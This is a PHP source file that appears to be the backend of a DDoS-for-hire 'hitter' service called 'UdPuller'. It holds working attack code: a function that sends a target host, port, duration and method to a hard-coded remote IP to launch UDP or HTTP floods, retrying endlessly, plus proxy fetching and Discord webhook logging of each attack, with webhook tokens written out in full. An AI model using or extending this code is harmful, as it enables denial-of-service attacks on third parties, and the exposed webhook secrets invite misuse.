<?php

$logwebhook = "https://discord.com/api/webhooks/1292460667684655144/qmnR1-f0bk7IAeOVCb1E8uudKct9Rs015nqd4omh9dUIVfNwFQysBksZCuS8Rcygp_w-";
$hitterlogwebhook = "https://discord.com/api/webhooks/1309865949297512500/p_discwlvs_FKH2A9iI0hp74d6f5-cBhuS-PBdKNdE86edhGT-jGOYeybUnrdbXBB-mc";

function wh_log($webhook_url, $msg, $un)
{
    $json_data = json_encode([
        "content" => $msg,
        "username" => "$un",
    ], JSON_UNESCAPED_SLASHES | JSON_UNESCAPED_UNICODE);
    $ch = curl_init($webhook_url);
    curl_setopt($ch, CURLOPT_HTTPHEADER, array(
        'Content-type: application/json'
    ));
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $json_data);
    curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
    curl_setopt($ch, CURLOPT_HEADER, 0);
    curl_exec($ch);
    curl_close($ch);
}

function GetClientIP() {
    if (!empty($_SERVER['HTTP_CLIENT_IP'])) {
        $ip = $_SERVER['HTTP_CLIENT_IP'];
    } elseif (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        $ip = $_SERVER['HTTP_X_FORWARDED_FOR'];
    } else {
        $ip = $_SERVER['REMOTE_ADDR'];
    }

    return filter_var($ip, FILTER_VALIDATE_IP);
}

function SendHitLog($username, $host, $type = "AUTO", $color = "1e23b0", $footer_text = "", $timestamp = null) {
    global $hitterlogwebhook;
    $ip = GetClientIP();
    if ($type == "AUTO") {
        $type = "UDP";
        if (strpos($host, "://") !== false) {
            $type = "HTTP";
        }
    }
    $embed = [
        "embeds" => [
            [
                "title" => "📄 Hitter Logs",
                "description" => "**$type** Attack Sent Using The Following Details",
                "color" => hexdec($color),
                "fields" => [
                    [
                        "name" => "📍 IP Address",
                        "value" => "`$ip`",
                        "inline" => true
                    ],
                    [
                        "name" => "🌐 Host",
                        "value" => "`$host`",
                        "inline" => true
                    ],
                    [
                        "name" => "👨 User",
                        "value" => "`$username`",
                        "inline" => true
                    ]
                ],
                "footer" => [
                    "text" => $footer_text
                ],
                "timestamp" => gmdate("Y-m-d\TH:i:s\Z")
            ]
        ],
        "username" => "UdPuller Hitter Logs"
    ];    

    $ch = curl_init();

    curl_setopt($ch, CURLOPT_URL, $hitterlogwebhook);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_POST, true);
    curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($embed));
    curl_setopt($ch, CURLOPT_HTTPHEADER, [
        'Content-Type: application/json'
    ]);

    $response = curl_exec($ch);

    curl_close($ch);

    return $response;
}

function GetProxy() {
    $ch = curl_init();

    curl_setopt($ch, CURLOPT_URL, "https://udmanservices.online/udrestore/api/1.0/?type=getrandomproxy");
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);

    $response = curl_exec($ch);

    if (curl_errno($ch)) {
        curl_close($ch);
        return null;
    }

    curl_close($ch);

    $proxyDetails = json_decode($response, true);

    if (isset($proxyDetails['proxy_address'], $proxyDetails['port'], $proxyDetails['username'], $proxyDetails['password'])) {
        return $proxyDetails;
    }

    return null;
}

function SendAttackRequest($host, $method, $time, $port = 53) {
    $params = [
        'target'   => $host,
        'port'     => $port,
        'duration' => $time,
        'method'   => $method,
    ];

    $ch = curl_init();

    $url = "http://205.185.117.89/api/" . '?' . http_build_query($params);

    while (true) {
        curl_setopt($ch, CURLOPT_URL, $url);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);


        $response = curl_exec($ch);

        if (curl_errno($ch)) {
            curl_setopt($ch, CURLOPT_PROXY, null);
            curl_setopt($ch, CURLOPT_PROXYUSERPWD, null);
            continue;
        }

        curl_close($ch);

        return $response;
    }
}

?>